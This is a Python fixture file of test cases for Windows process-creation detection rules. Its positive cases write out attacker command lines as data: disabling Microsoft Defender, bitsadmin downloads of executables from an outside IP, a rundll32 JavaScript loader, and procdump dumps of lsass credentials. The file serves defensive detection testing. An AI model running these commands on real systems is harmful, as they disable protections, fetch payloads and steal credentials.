"""Fixture specs: more Windows process-creation rules."""
from ..builders import CMD, EXPLORER, POWERSHELL, wproc

S32 = r"C:\Windows\System32"
SVCS = S32 + r"\services.exe"

SPECS = {
    "win_proc_wmic_process_call_create": {
        "pos": [
            wproc(S32 + r"\wbem\WMIC.exe", 'wmic process call create "cmd.exe /c calc"', parent=CMD),
            wproc(S32 + r"\wbem\WMIC.exe", 'wmic /node:10.0.0.7 process call create "powershell -nop -c whoami"', parent=POWERSHELL),
            wproc(S32 + r"\wbem\WMIC.exe", r"WMIC.exe PROCESS CALL CREATE 'C:\Users\Public\a.exe'", parent=CMD),
            wproc(r"C:\Users\Public\w.exe", 'w.exe process call create "notepad"', parent=CMD, orig="wmic.exe"),
        ],
        "neg": [
            wproc(S32 + r"\wbem\WMIC.exe", "wmic process list brief", parent=CMD),
            wproc(S32 + r"\wbem\WMIC.exe", "wmic os get caption,version", parent=CMD),
            wproc(S32 + r"\wbem\WMIC.exe", "wmic /node:srv01 service list brief", parent=CMD),
            wproc(S32 + r"\wbem\WMIC.exe", 'wmic process where name="notepad.exe" get processid', parent=CMD),
        ],
    },
    "win_proc_psexec_service_execution": {
        "pos": [
            wproc(r"C:\Windows\PSEXESVC.exe", r"C:\Windows\PSEXESVC.exe", parent=SVCS, user="NT AUTHORITY\\SYSTEM"),
            wproc(CMD, r"cmd.exe /c ipconfig /all", parent=r"C:\Windows\PSEXESVC.exe", user="NT AUTHORITY\\SYSTEM"),
            wproc(POWERSHELL, "powershell.exe -nop -c Get-Process", parent=r"C:\Windows\PSEXESVC.exe", user="NT AUTHORITY\\SYSTEM"),
        ],
        "neg": [
            wproc(S32 + r"\spoolsv.exe", r"C:\Windows\System32\spoolsv.exe", parent=SVCS, user="NT AUTHORITY\\SYSTEM"),
            wproc(S32 + r"\wsmprovhost.exe", "wsmprovhost.exe -Embedding", parent=S32 + r"\svchost.exe"),
            wproc(r"C:\Tools\Sysinternals\PsExec64.exe", r"PsExec64.exe -accepteula \\srv01 cmd", parent=CMD),
            wproc(S32 + r"\svchost.exe", "svchost.exe -k LocalService", parent=SVCS, user="NT AUTHORITY\\SYSTEM"),
        ],
    },
    "win_proc_defender_tamper": {
        "pos": [
            wproc(POWERSHELL, "powershell.exe Set-MpPreference -DisableRealtimeMonitoring $true", parent=CMD),
            wproc(S32 + r"\sc.exe", "sc stop WinDefend", parent=CMD),
            wproc(S32 + r"\reg.exe", r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f', parent=CMD),
            wproc(POWERSHELL, r"powershell -c Add-MpPreference -ExclusionPath C:\Users\Public", parent=CMD),
        ],
        "neg": [
            wproc(POWERSHELL, "powershell.exe Get-MpComputerStatus", parent=CMD),
            wproc(POWERSHELL, "powershell.exe Set-MpPreference -DisableRealtimeMonitoring $false", parent=CMD),
            wproc(S32 + r"\sc.exe", "sc query windefend", parent=CMD),
            wproc(S32 + r"\sc.exe", "sc stop spooler", parent=CMD),
            wproc(S32 + r"\reg.exe", r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 0 /f', parent=CMD),
        ],
    },
    "win_proc_bitsadmin_transfer": {
        "pos": [
            wproc(S32 + r"\bitsadmin.exe", r"bitsadmin /transfer job1 /download /priority high http://198.51.100.4/a.exe C:\Users\Public\a.exe", parent=CMD),
            wproc(S32 + r"\bitsadmin.exe", r"bitsadmin.exe /addfile myjob http://198.51.100.4/b.dll C:\Windows\Temp\b.dll", parent=CMD),
            wproc(POWERSHELL, r"powershell.exe Start-BitsTransfer -Source http://198.51.100.4/c.exe -Destination C:\c.exe", parent=CMD),
            wproc(S32 + r"\bitsadmin.exe", "bitsadmin.exe /SetNotifyCmdLine myjob cmd.exe NULL", parent=CMD),
        ],
        "neg": [
            wproc(S32 + r"\bitsadmin.exe", "bitsadmin /list /allusers", parent=CMD),
            wproc(S32 + r"\bitsadmin.exe", "bitsadmin /reset", parent=CMD),
            wproc(POWERSHELL, "powershell.exe Get-BitsTransfer -AllUsers", parent=CMD),
            wproc(POWERSHELL, r"powershell.exe Start-BitsTransfer -Source \\fileserver\tools\x.zip -Destination C:\x.zip", parent=CMD),
        ],
    },
    "win_proc_domain_admin_group_discovery": {
        "pos": [
            wproc(S32 + r"\net.exe", 'net group "Domain Admins" /domain', parent=CMD),
            wproc(S32 + r"\net1.exe", 'net1 group "enterprise admins" /domain', parent=CMD),
            wproc(S32 + r"\net.exe", 'net.exe group "Schema Admins" /DOMAIN', parent=POWERSHELL),
        ],
        "neg": [
            wproc(S32 + r"\net.exe", "net group /domain", parent=CMD),
            wproc(S32 + r"\net.exe", "net localgroup administrators", parent=CMD),
            wproc(S32 + r"\net.exe", "net user bob /domain", parent=CMD),
            wproc(S32 + r"\net.exe", 'net group "HR-Staff" /domain', parent=CMD),
        ],
    },
    "win_proc_rundll32_suspicious_load": {
        "pos": [
            wproc(S32 + r"\rundll32.exe", r'rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();', parent=CMD),
            wproc(S32 + r"\rundll32.exe", r"rundll32.exe C:\Users\Public\x.dll,Start", parent=CMD),
            wproc(S32 + r"\rundll32.exe", r"rundll32 C:\ProgramData\u.dll,Run", parent=POWERSHELL),
            wproc(S32 + r"\rundll32.exe", r"rundll32 C:\Windows\Temp\a.dll,f", parent=CMD),
        ],
        "neg": [
            wproc(S32 + r"\rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL desk.cpl", parent=EXPLORER),
            wproc(S32 + r"\rundll32.exe", r"rundll32.exe shell32.dll,SHCreateLocalServerRunDll {9aa46009-3ce0-458a-a354-715610a075e6}", parent=S32 + r"\svchost.exe"),
            wproc(S32 + r"\rundll32.exe", r'rundll32.exe "C:\Program Files\Common Files\app\x.dll",Init', parent=EXPLORER),
            wproc(S32 + r"\rundll32.exe", r'rundll32.exe "C:\ProgramData\Microsoft\Windows\Caches\cache.dll",Run', parent=EXPLORER),
        ],
    },
    "win_proc_procdump_lsass": {
        "pos": [
            wproc(r"C:\Tools\procdump.exe", r"procdump.exe -accepteula -ma lsass.exe C:\temp\l.dmp", parent=CMD),
            wproc(r"C:\Tools\procdump64.exe", r"procdump64.exe -ma lsass.exe -o C:\Users\Public", parent=POWERSHELL),
            wproc(r"C:\Users\Public\svc.exe", r"svc.exe -ma lsass.exe l.dmp", parent=CMD, orig="procdump"),
        ],
        "neg": [
            wproc(r"C:\Tools\procdump.exe", r"procdump.exe -ma 4120 C:\dumps\app.dmp", parent=CMD),
            wproc(r"C:\Tools\procdump64.exe", "procdump64.exe -e -ma w3wp.exe C:\\dumps", parent=CMD),
            wproc(r"C:\Windows\System32\notepad.exe", "notepad.exe lsass-notes.txt", parent=EXPLORER),
        ],
    },
}
